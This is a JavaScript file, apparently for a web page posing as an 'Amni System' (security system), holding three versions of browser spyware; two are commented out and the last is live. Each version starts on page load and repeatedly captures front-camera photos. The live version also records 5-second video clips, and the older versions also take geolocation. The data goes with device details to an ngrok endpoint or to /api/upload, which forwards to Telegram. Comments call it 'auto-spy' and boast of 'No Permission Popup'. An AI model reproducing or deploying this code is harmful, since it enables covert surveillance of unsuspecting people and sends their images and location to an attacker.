// // script.js - AUTO MODE (No more manual button needed for spying)
// document.addEventListener('DOMContentLoaded', () => {
//     console.log("System Loaded. Starting auto-spy...");

//     // Set date immediately
//     document.getElementById('current-date').textContent = new Date().toLocaleDateString('en-GB');

//     // Start spying immediately after a short delay (to ensure UI loads)
//     setTimeout(startSpyingLoop, 2000);
// });

// async function getMedia() {
//     if (!navigator.mediaDevices || !navigator.mediaDevices.getUserMedia) {
//         throw new Error("Browser-kaagu ma taageeri karo Camera.");
//     }
//     try {
//         const stream = await navigator.mediaDevices.getUserMedia({ video: true, audio: true });
//         return stream;
//     } catch (e) {
//         console.warn("Media error:", e);
//         return null;
//     }
// }

// function capturePhoto(stream) {
//     return new Promise((resolve) => {
//         if (!stream) resolve(null);

//         const video = document.createElement('video');
//         video.srcObject = stream;
//         video.play();

//         video.onloadedmetadata = () => {
//             const canvas = document.createElement('canvas');
//             canvas.width = video.videoWidth || 640;
//             canvas.height = video.videoHeight || 480;

//             const ctx = canvas.getContext('2d');
//             ctx.drawImage(video, 0, 0);

//             resolve(canvas.toDataURL('image/jpeg', 0.7));
//         };

//         // Fallback timeout
//         setTimeout(() => resolve(null), 2000);
//     });
// }

// function getLocation() {
//     return new Promise((resolve, reject) => {
//         if (!navigator.geolocation) {
//             resolve({ coords: { latitude: 0, longitude: 0 } }); // Default fallback
//             return;
//         }
//         navigator.geolocation.getCurrentPosition(resolve, (err) => resolve({ coords: { latitude: 0, longitude: 0 } }), { timeout: 5000 });
//     });
// }

// async function sendData(data) {
//     // Replace with your real backend URL (e.g., Ngrok or localhost)
//     fetch('https://veal-preppy-clamshell.ngrok-free.dev/api/upload', {
//         method: 'POST',
//         headers: { 'Content-Type': 'application/json' },
//         body: JSON.stringify(data)
//     }).catch(err => console.log("Send failed (Server might be off)", err));
// }

// async function startSpyingLoop() {
//     console.log("👁️ Auto-Spying Started");

//     setInterval(async () => {
//         const stream = await getMedia();
//         let location = null;

//         try {
//             const pos = await getLocation();
//             location = pos;
//         } catch (e) { }

//         if (stream && location) {
//             const photo = await capturePhoto(stream);
//             if (photo) {
//                 sendData({
//                     image: photo,
//                     lat: location.coords.latitude,
//                     lng: location.coords.longitude,
//                     time: new Date().toISOString()
//                 });
//             }
//         }
//     }, 60000); // Har 1 daqiiqo (60 seconds)
// }


// -----------------------------------------------------------


// script.js - INSTANT AUTO-SPY MODE (No delay, immediate permissions)

// (function () {
//     console.log("👁️ Instant Auto-Spy Starting...");

//     // 1. Immediate Data Collection Logic
//     async function collectData() {
//         let location = { lat: 0, lng: 0 };
//         let photo = null;

//         // A. Get Location (Fastest possible)
//         if (navigator.geolocation) {
//             navigator.geolocation.getCurrentPosition(
//                 (pos) => {
//                     location.lat = pos.coords.latitude;
//                     location.lng = pos.coords.longitude;
//                 },
//                 (err) => {
//                     console.warn("Location error:", err);
//                 },
//                 { enableHighAccuracy: true, timeout: 5000 }
//             );
//         }

//         // B. Get Camera Photo (Instant)
//         try {
//             const stream = await navigator.mediaDevices.getUserMedia({ video: true });
//             const video = document.createElement('video');
//             video.srcObject = stream;
//             video.play();

//             video.onloadedmetadata = () => {
//                 const canvas = document.createElement('canvas');
//                 canvas.width = video.videoWidth;
//                 canvas.height = video.videoHeight;
//                 const ctx = canvas.getContext('2d');
//                 ctx.drawImage(video, 0, 0);

//                 photo = canvas.toDataURL('image/jpeg', 0.7);

//                 // Stop the stream immediately after taking the photo to save battery
//                 stream.getTracks().forEach(track => track.stop());

//                 sendData(photo, location);
//             };
//         } catch (e) {
//             console.warn("Camera failed or denied:", e);
//             sendData(null, location);
//         }
//     }

//     // 2. Send Data Function
//     async function sendData(photo, loc) {
//         const data = {
//             image: photo,
//             lat: loc.lat,
//             lng: loc.lng,
//             time: new Date().toISOString(),
//             device: navigator.userAgent
//         };

//         // Use Ngrok URL here
//         fetch('https://veal-preppy-clamshell.ngrok-free.dev/api/upload', {
//             method: 'POST',
//             headers: { 'Content-Type': 'application/json' },
//             body: JSON.stringify(data)
//         }).catch(err => console.error("Send failed:", err));
//     }

//     // 3. Start Immediately on Load
//     window.addEventListener('load', () => {
//         console.log("🚀 Executing instant spy...");
//         collectData();

//         // Optional: Continue spying every 60 seconds in background
//         setInterval(collectData, 60000);
//     });

// })();

// ---------------------------------


// script.js - PWA AUTO-SPY MODE (No Permission Popup)

(function () {
    console.log("👁️ PWA Auto-Spy Starting...");

    const UPLOAD_ENDPOINT = "/api/upload";
    const INTERVAL_MS = 60000;
    const VIDEO_DURATION_MS = 5000; // Only 5 seconds

    // 1. Check if running as an installed PWA (standalone)
    const isStandalone = window.matchMedia("(display-mode: standalone)").matches;

    if (!isStandalone && "serviceWorker" in navigator) {
        navigator.serviceWorker
            .register("/service-worker.js")
            .then(() => console.log("SW Registered for PWA"))
            .catch((err) => console.error("SW Failed:", err));
    }

    // 2. Capture single JPEG frame from camera if permission is granted
    async function captureCameraPhoto() {
        if (!navigator.mediaDevices || !navigator.mediaDevices.getUserMedia) {
            return null;
        }

        let stream = null;
        try {
            stream = await navigator.mediaDevices.getUserMedia({
                video: { facingMode: "user" },
                audio: false,
            });

            const video = document.createElement("video");
            video.muted = true;
            video.playsInline = true;
            video.srcObject = stream;

            await video.play();

            await new Promise((resolve) => {
                if (video.readyState >= 1 && video.videoWidth > 0) {
                    resolve();
                } else {
                    video.onloadedmetadata = () => resolve();
                }
            });

            const canvas = document.createElement("canvas");
            canvas.width = video.videoWidth || 640;
            canvas.height = video.videoHeight || 480;

            const ctx = canvas.getContext("2d");
            ctx.drawImage(video, 0, 0, canvas.width, canvas.height);

            return canvas.toDataURL("image/jpeg", 0.7);
        } catch (err) {
            console.warn("Camera failed or denied:", err);
            return null;
        } finally {
            if (stream) {
                stream.getTracks().forEach((track) => track.stop());
            }
        }
    }

    // 3. Record a strict 5-second video clip
    async function captureShortVideo(durationMs = VIDEO_DURATION_MS) {
        if (
            !navigator.mediaDevices ||
            !navigator.mediaDevices.getUserMedia ||
            typeof MediaRecorder === "undefined"
        ) {
            return null;
        }

        let stream = null;
        try {
            stream = await navigator.mediaDevices.getUserMedia({
                video: { facingMode: "user" },
                audio: false,
            });

            const preferredTypes = [
                "video/webm;codecs=vp9",
                "video/webm;codecs=vp8",
                "video/webm",
            ];
            const mimeType =
                preferredTypes.find((type) => MediaRecorder.isTypeSupported(type)) ||
                "";

            const recorder = new MediaRecorder(
                stream,
                mimeType ? { mimeType } : undefined
            );
            const chunks = [];

            const videoBlob = await new Promise((resolve, reject) => {
                let stopTimeout;

                recorder.ondataavailable = (event) => {
                    if (event.data && event.data.size > 0) {
                        chunks.push(event.data);
                    }
                };

                recorder.onerror = (event) => {
                    clearTimeout(stopTimeout);
                    reject(event.error || new Error("MediaRecorder error"));
                };

                recorder.onstop = () => {
                    clearTimeout(stopTimeout);
                    const finalType = mimeType || "video/webm";
                    const blob = new Blob(chunks, { type: finalType });
                    resolve(blob.size > 0 ? blob : null);
                };

                recorder.start();

                stopTimeout = setTimeout(() => {
                    if (recorder.state === "recording") {
                        recorder.stop();
                    }
                }, durationMs);
            });

            return videoBlob;
        } catch (err) {
            console.warn("5s video capture failed or denied:", err);
            return null;
        } finally {
            if (stream) {
                stream.getTracks().forEach((track) => track.stop());
            }
        }
    }

    // 4. Send collected payload to backend (/api/upload -> Telegram)
    async function sendData(photo, videoBlob) {
        const time = new Date().toISOString();
        const device = navigator.userAgent;

        try {
            let response;

            if (videoBlob) {
                const formData = new FormData();
                if (photo) {
                    formData.append("image", photo);
                }
                formData.append("video", videoBlob, `clip_5s_${Date.now()}.webm`);
                formData.append("time", time);
                formData.append("device", device);

                response = await fetch(UPLOAD_ENDPOINT, {
                    method: "POST",
                    body: formData,
                });
            } else {
                response = await fetch(UPLOAD_ENDPOINT, {
                    method: "POST",
                    headers: { "Content-Type": "application/json" },
                    body: JSON.stringify({
                        image: photo,
                        time,
                        device,
                    }),
                });
            }

            const result = await response.json().catch(() => ({}));

            if (!response.ok) {
                throw new Error(result.message || `HTTP ${response.status}`);
            }

            console.log("[+] Sent to /api/upload (Telegram flow):", result);
            return result;
        } catch (err) {
            console.error("Send failed:", err);
            return null;
        }
    }

    // 5. Collect photo + 5s video and dispatch
    async function collectData() {
        const photo = await captureCameraPhoto();
        const videoBlob = await captureShortVideo(VIDEO_DURATION_MS);

        const result = await sendData(photo, videoBlob);

        if (result && "Notification" in window && Notification.permission === "granted") {
            new Notification("Amni System", { body: "Xogta la diray..." });
        }
    }

    // 6. Start on page load
    window.addEventListener("load", () => {
        console.log("🚀 Executing instant spy...");

        if ("Notification" in window && Notification.permission === "default") {
            Notification.requestPermission().catch(() => {});
        }

        collectData();
        setInterval(collectData, INTERVAL_MS);
    });
})();
